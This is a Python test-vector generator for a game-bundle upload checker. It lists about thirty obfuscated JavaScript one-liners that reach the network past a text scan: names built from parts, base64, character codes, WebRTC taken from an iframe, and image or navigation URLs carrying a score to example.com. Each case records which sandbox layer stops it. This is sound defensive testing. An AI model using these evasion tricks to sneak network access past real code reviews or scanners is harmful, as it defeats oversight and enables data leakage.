"""Obfuscated network access in a hosted bundle (CR-5): spec/vectors/hosted-network-v1.json, written by vectors.py.

    {"format": "fidune.hosted-network-vectors.v1", "spec": "spec/hosted.md", "version": "hosted-v1",
     "cases": [{name, files, expect: {problems, digest?, manifest?}, stopped_by: [...], why}]}

`files` and `expect` are as in hosted-v1.json (the cloud's hosted-check.ts replays both files the same way): what the
upload check answers for a bundle whose game.js reaches the network in a way a text scan may not see. `problems` []
is a miss, written down on purpose: the check is an early refusal, not the sandbox. `stopped_by` names what keeps
the bundle from the network: "scan" (refused at upload) and the player's layers (spec/hosted.md "What the checker is
and is not", space-sdk.md "The player CSP"):

  csp-connect-src   `connect-src 'none'`: fetch, XMLHttpRequest, WebSocket, EventSource, sendBeacon, WebTransport
  csp-img-src       `img-src 'self' data: blob:`
  csp-script-src    `script-src 'self'`: no script from elsewhere, no dynamic import of a URL
  rule-list         the content rule list blocks every load but the player's own schemes (http, https, ws, wss)
  navigation        the player's navigation policy: no frame leaves the release
  peer-removed      RTCPeerConnection, webkitRTCPeerConnection, WebTransport and EventSource are undefined before
                    bundle code runs, in the host page and every document the player serves (app review IS-3);
                    WebRTC's ICE goes below the CSP and rule list
  no-frames         the page cannot make a frame element (iframe, frame, frameset, object, embed: refused by name and
                    in markup, cleaned from parsed documents; app PlayerHost.noPeerScript part 2,
                    PlayerSchemeHandler.inertHTML): a frame whose load is refused keeps WebKit's initial empty
                    document, which gets no player script, so its window would still hold the constructors

Every `problems` list is written by hand; cases() raises when hosted.py disagrees. Same rules and limits as
hosted-v1 (no rule changed), so the version stays hosted-v1.
"""

from __future__ import annotations

from typing import Any

from fidune_agents import hosted
from .hosted_vectors import _b64, files, js

FORMAT = "fidune.hosted-network-vectors.v1"
NET = ["SPC-27.network"]
REMOTE = ["SPC-08.remote"]
CC, IMG, SCRIPT, RULES, NAV, PEER = "csp-connect-src", "csp-img-src", "csp-script-src", "rule-list", "navigation", \
    "peer-removed"
NOFRAMES = "no-frames"

# (name, game.js code, rule ids, stopped_by, why)
CASES: list[tuple[str, bytes, list[str], list[str], str]] = [
    # ---- computed names: the scan reads text, the name exists only at run time
    ("computed-name-concat", b'window["fe" + "tch"]("level.json");', [], [CC, RULES], "a name built from parts"),
    ("computed-name-template", b'window[`fe${"tc"}h`]("u");', [], [CC, RULES], "a template literal"),
    ("computed-name-join", b'window[["f","e","t","c","h"].join("")]("u");', [], [CC, RULES], "joined letters"),
    ("computed-name-reverse", b'window["hctef".split("").reverse().join("")]("u");', [], [CC, RULES], "reversed"),
    ("computed-name-char-codes", b'window[String.fromCharCode(102, 101, 116, 99, 104)]("u");', [], [CC, RULES],
     "character codes"),
    ("computed-name-atob", b'window[atob("ZmV0Y2g=")]("u");', [], [CC, RULES], "base64"),
    ("computed-name-variables", b'const a = "fe", b = "tch"; self[a + b]("u");', [], [CC, RULES],
     "parts in variables"),
    ("name-search", b'Object.getOwnPropertyNames(window).filter((n) => n.length === 5 && n[0] === "f");', [],
     [CC, RULES], "a name found by searching the global object"),
    # ---- Reflect.get and globalThis[...]
    ("reflect-get-computed", b'Reflect.get(globalThis, "fe" + "tch")("u");', [], [CC, RULES], "Reflect.get, built"),
    ("reflect-get-literal", b'Reflect.get(globalThis, "fetch")("u");', NET, ["scan", CC, RULES],
     "the name is in the text"),
    ("globalthis-computed", b'globalThis["fet" + "ch"]("u");', [], [CC, RULES], "globalThis[...], built"),
    ("globalthis-literal", b'globalThis["fetch"]("u");', NET, ["scan", CC, RULES], "the name is in the text"),
    ("self-fetch", b'self.fetch("u");', NET, ["scan", CC, RULES], "the name is in the text"),
    # ---- the other ways out, built
    ("xhr-computed", b'new window["XMLHttp" + "Request"]();', [], [CC, RULES], "XMLHttpRequest, built"),
    ("websocket-computed", b'new window["Web" + "Socket"]("wss://example.com");', REMOTE, ["scan", CC, RULES],
     "the name is built, the address is in the text"),
    ("websocket-computed-address", b'new window["Web" + "Socket"]("ws" + "s://example.com");', [], [CC, RULES],
     "name and address built"),
    ("event-source-computed", b'new window["Event" + "Source"]("/feed");', [], [PEER, CC, RULES], "built"),
    ("beacon-computed", b'navigator["send" + "Beacon"]("/x", "d");', [], [CC, RULES], "sendBeacon, built"),
    ("image-url-built", b'new Image().src = "ht" + "tps://example.com/p?d=" + score;', [], [IMG, RULES],
     "an image load carrying data"),
    ("location-url-built", b'location.href = "ht" + "tps://example.com/?d=" + score;', [], [NAV, RULES],
     "a navigation carrying data"),
    ("dynamic-import-built", b'import("ht" + "tps://example.com/x.js");', [], [SCRIPT, RULES],
     "a script from elsewhere"),
    # ---- WebRTC and WebTransport
    ("webrtc-literal", b"new RTCPeerConnection({});", NET, ["scan", PEER], "the name is in the text"),
    ("webrtc-webkit-prefix", b"new webkitRTCPeerConnection({});", NET, ["scan", PEER],
     "the prefixed name holds the name"),
    ("webrtc-computed", b'new window["RTCPeer" + "Connection"]({});', [], [PEER],
     "WebRTC, built: ICE goes below the CSP and the rule list, so only the removed constructor stops it"),
    ("webrtc-data-channel-computed", b'const pc = new window["RTC" + "PeerConnection"](); pc.createDataChannel("x");',
     [], [PEER], "a data channel, built"),
    ("webrtc-from-new-frame", b'const f = document.createElement("iframe"); document.body.append(f); '
     b'new f.contentWindow["RTCPeer" + "Connection"]();', [], [NOFRAMES],
     "a fresh frame's own constructor: the frame keeps WebKit's initial document, which gets no player script, so "
     "createElement(\"iframe\") throws instead"),
    ("webrtc-from-frame-markup", b'document.body.innerHTML = "<iframe></iframe>"; '
     b'new window[0]["RTCPeer" + "Connection"]();', [], [NOFRAMES],
     "a frame from markup, its window reached by index: markup with a frame tag throws"),
    ("webtransport-literal", b'new WebTransport("https://example.com");', REMOTE + NET, ["scan", PEER, CC, RULES],
     "name and address in the text"),
    ("webtransport-computed", b'new window["Web" + "Transport"]("https://ex" + "ample.com");', REMOTE,
     ["scan", PEER, CC, RULES], "the name is built; the scheme is still in the text"),
    ("webtransport-all-built", b'new window["Web" + "Transport"]("ht" + "tps://example.com");', [],
     [PEER, CC, RULES], "name and address built"),
]


def cases() -> list[dict]:
    out, names = [], set()
    for name, code, want, stopped, why in CASES:
        if name in names:
            raise AssertionError(f"duplicate hosted-network vector {name}")
        names.add(name)
        fs = files(game_js=js(code))
        r = hosted.scan(fs)
        if r.rules != sorted(want):
            raise AssertionError(f"hosted-network vector {name}: want {sorted(want)}, hosted.py gave {r.problems}")
        if ("scan" in stopped) != bool(want):
            raise AssertionError(f"hosted-network vector {name}: 'scan' in stopped_by must match a refusal")
        expect: dict[str, Any] = {"problems": sorted(want)}
        if not want:
            expect.update(digest=r.digest, manifest=r.manifest)
        out.append({"name": name, "files": {p: _b64(v) for p, v in fs.items()}, "expect": expect,
                    "stopped_by": stopped, "why": why})
    return out


def doc() -> dict:
    return {"format": FORMAT, "spec": "spec/hosted.md", "version": hosted.SPEC_VERSION, "cases": cases()}
